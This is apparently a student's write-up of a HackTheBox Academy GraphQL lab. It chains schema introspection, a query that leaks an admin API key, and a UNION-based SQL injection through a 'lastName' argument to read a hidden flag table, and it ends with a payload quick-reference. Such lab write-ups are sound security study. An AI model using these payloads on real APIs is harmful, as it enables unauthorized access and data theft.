---
tags: [htb, graphql, introspection, broken-access-control, sql-injection, union-based, api-key]
assessment: HTB GraphQL — Skills Assessment
type: academy
created: 2026-12-19
---

# GraphQL Chain: Leaked Admin Key → Gated Query → UNION SQLi

> [!summary] Core idea
> Introspection is the master key. It exposes a query that **leaks every API key** (including the admin's), and a second query that is **gated behind an API key** and takes a user-controlled `lastName` argument. The leaked key unlocks the gated query; the `lastName` argument is a SQL injection sink. So one broken-access-control bug feeds a UNION-based SQLi, pulling the flag out of a table the GraphQL schema never exposes.

---

## Stage 1 — Recon: fingerprint the engine

Locate the endpoint and identify the engine with `graphw00f`:

```shellsession
p3sta@htb[/htb]$ python3 main.py -d -f -t http://SERVER_IP:PORT
[!] Found GraphQL at http://SERVER_IP:PORT/graphql
[*] Discovered GraphQL Engine: (Graphene)
[!] Technologies: Python
```

Then a quick config audit with `graphql-cop`:

```shellsession
p3sta@htb[/htb]$ python3 graphql-cop.py -t http://SERVER_IP:PORT/graphql
[LOW]    Field Suggestions - Field Suggestions are Enabled (Information Leakage)
[LOW]    GraphQL IDE - GraphiQL Explorer/Playground Enabled (Information Leakage)
[HIGH]   Introspection - Introspection Query Enabled (Information Leakage)
...
```

Three findings decide the path:
- **Introspection enabled** → dump the whole schema.
- **GraphiQL enabled** → craft queries in the browser, no JSON-escaping.
- **No batching/field-duplication findings** → DoS/brute-force is *not* the intended route; this is an access-control + injection box.

---

## Stage 2 — Introspection: map the schema

Run the introspection query and visualize it in GraphQL-Voyager. The `Query` type exposes:

| Query | Returns | Arguments |
|---|---|---|
| `allEmployees` | `[EmployeeObject]` | — |
| `employeeByUsername` | `EmployeeObject` | username |
| `allProducts` | `[ProductObject]` | — |
| `productByName` | `ProductObject` | name |
| `activeApiKeys` | `[ApiKeyObject]` | — |
| `allCustomers` | `[CustomerObject]` | apiKey |
| `customerByName` | `CustomerObject` | **apiKey, lastName** |

Types (field counts matter for UNION injection):
- `EmployeeObject` → id, username, employeeId, role (4)
- `ProductObject` → id, name, stock (3)
- `ApiKeyObject` → id, role, key (3)
- `CustomerObject` → id, firstName, lastName, address (**4**)

> [!note] No flag field in the schema
> There is no `flag`, `password`, or `secret` field anywhere in the schema. That's the tell: the flag lives in a table GraphQL does **not** expose, so it has to come out via SQL injection — not a direct query.

---

## Stage 3 — Broken access control: leak the admin API key

The `activeApiKeys` query takes no arguments and, as a plain guest, dumps **every active API key with its role**:

```graphql
{
  activeApiKeys {
    key
    role
    id
  }
}
```

```json
{
  "data": {
    "activeApiKeys": [
      { "key": "fbb64ce2...", "role": "guest", "id": "QXBpS2V5T2JqZWN0OjE=" },
      { "key": "9cf8622b...", "role": "guest", "id": "QXBpS2V5T2JqZWN0OjI=" },
      { "key": "<ADMIN_API_KEY>", "role": "admin", "id": "QXBpS2V5T2JqZWN0OjM=" }
    ]
  }
}
```

The **admin** key is right there. (The `id` values are Relay global IDs — `base64("ApiKeyObject:<n>")` — so `QXBpS2V5T2JqZWN0OjM=` decodes to `ApiKeyObject:3`. Forgeable, but not needed here.)

---

## Stage 4 — The gated query reveals its real arguments

`customerByName` isn't callable blind. Sending a wrong argument triggers Graphene's **field suggestions** (an info-leak graphql-cop flagged), which hand over the real argument names in the error:

```json
{
  "errors": [
    { "message": "Unknown argument \"name\" on field \"customerByName\" of type \"Query\"." },
    { "message": "Field \"customerByName\" argument \"apiKey\" of type \"String!\" is required but not provided." },
    { "message": "Field \"customerByName\" argument \"lastName\" of type \"String!\" is required but not provided." }
  ]
}
```

So the query needs **`apiKey`** (the gate) and **`lastName`** (the lookup). This is exactly why the admin key was worth leaking — it unlocks this query. A legit call with the admin key works and returns real customer data:

```graphql
{
  allCustomers(apiKey: "<ADMIN_API_KEY>") {
    id
    firstName
    lastName
    address
  }
}
```

```json
{
  "data": {
    "allCustomers": [
      { "firstName": "Antony",   "lastName": "Blair",    "address": "13 Hide A Way Road..." },
      { "firstName": "Margaret", "lastName": "Liverman", "address": "4797 New Street..." },
      { "firstName": "Billy",    "lastName": "Sawyer",   "address": "587 Hickory Lane..." }
    ]
  }
}
```

Three customers, **no flag in the data** — confirming the flag is hidden in another table.

---

## Stage 5 — SQL injection through `lastName`

With a valid `apiKey`, the `lastName` argument flows into a backend SQL lookup. Test the column count with a `UNION SELECT` (CustomerObject has 4 fields → try 4 columns):

```graphql
{ customerByName(apiKey: "<ADMIN_API_KEY>", lastName: "Blair' UNION SELECT 1,2,3,4-- -") { id firstName lastName address } }
```

No SQL error → **injection confirmed and the column count is 4.**

> [!warning] Use a non-matching name so the UNION row surfaces
> `customerByName` returns a **single object**. Injecting after a *matching* last name (`Blair'`) returns Blair's real row and silently drops the UNION row. The fix: inject after a value that matches **no** customer, so the original query is empty and only the injected row comes back. `Antony` works — it's a *first* name, so there is no customer with `lastName = "Antony"`.

Mapping the columns to fields confirms `UNION SELECT 1,2,3,4` → `firstName=2`, `lastName=3`, `address=4`, so **column 3 reflects into the `lastName` field** — a convenient place to drop stolen data.

---

## Stage 6 — Exfiltrate the flag

The schema named no flag field, but a `flag` table exists. Select its `flag` column into column position 3 (the one that reflects into `lastName`), using a non-matching last name so only the injected row returns:

```graphql
{
  customerByName(apiKey: "<ADMIN_API_KEY>", lastName: "Antony' UNION SELECT 1,2,flag,4 FROM flag-- -") {
    id
    firstName
    lastName
    address
  }
}
```

```json
{
  "data": {
    "customerByName": {
      "id": "Q3VzdG9tZXJPYmplY3Q6MQ==",
      "firstName": "2",
      "lastName": "HTB{<REDACTED>}",
      "address": "4"
    }
  }
}
```

The flag comes back in the `lastName` field. Done.

> [!note] If the table/column names weren't guessable
> Here `flag`/`flag` were a lucky guess. The reliable route is to enumerate first:
> - Tables: `... UNION SELECT 1,2,3,GROUP_CONCAT(table_name) FROM information_schema.tables WHERE table_schema=database()-- -`
> - Columns: `... UNION SELECT 1,2,3,GROUP_CONCAT(column_name) FROM information_schema.columns WHERE table_name='flag'-- -`
> - Data: `... UNION SELECT 1,2,flag,4 FROM flag-- -`

---

## The chain in one line

**Fingerprint (Graphene) → introspection maps the schema → `activeApiKeys` leaks the admin API key (broken access control) → the key unlocks `customerByName` → field-suggestion errors reveal the `lastName` argument → UNION-based SQLi through `lastName` (4 columns, non-matching name to surface the row) → read the `flag` table → flag.**

---

## Reusable takeaways

- [ ] **Introspection is the master key.** It exposed the key-leaking query, the gated query, and the injectable argument in one pass. First move on any GraphQL target where it's enabled.
- [ ] **`activeApiKeys` = broken access control.** A guest listing every key, including admin's, is the whole pivot — disclosure feeds the next stage, the recurring theme.
- [ ] **Field suggestions leak the real arguments.** A deliberately wrong argument makes Graphene tell you the correct names (`apiKey`, `lastName`) — recon for free.
- [ ] **GraphQL arguments are SQL injection sinks.** `lastName` flows into a backend query; a UNION pulls data the schema never exposes (the `flag` table), same as the module's hidden `secret` table.
- [ ] **Single-object queries need a non-matching value.** When the query returns one row, inject after a value that matches nothing so the original result is empty and the UNION row surfaces.
- [ ] **Schema field counts = UNION column counts.** `CustomerObject`'s 4 fields told us to use 4 columns up front — no `ORDER BY` fuzzing needed.

## Payload quick-reference

```graphql
# 1. Leak API keys (as guest) -> grab the admin key
{ activeApiKeys { key role id } }

# 2. Confirm injection + column count (4)
{ customerByName(apiKey: "<ADMIN_API_KEY>", lastName: "Blair' UNION SELECT 1,2,3,4-- -") { firstName lastName address } }

# 3. Enumerate (non-matching name surfaces the UNION row)
{ customerByName(apiKey: "<ADMIN_API_KEY>", lastName: "zzz' UNION SELECT 1,2,3,GROUP_CONCAT(table_name) FROM information_schema.tables WHERE table_schema=database()-- -") { address } }

# 4. Exfiltrate the flag (column 3 -> lastName field)
{ customerByName(apiKey: "<ADMIN_API_KEY>", lastName: "Antony' UNION SELECT 1,2,flag,4 FROM flag-- -") { lastName } }
```
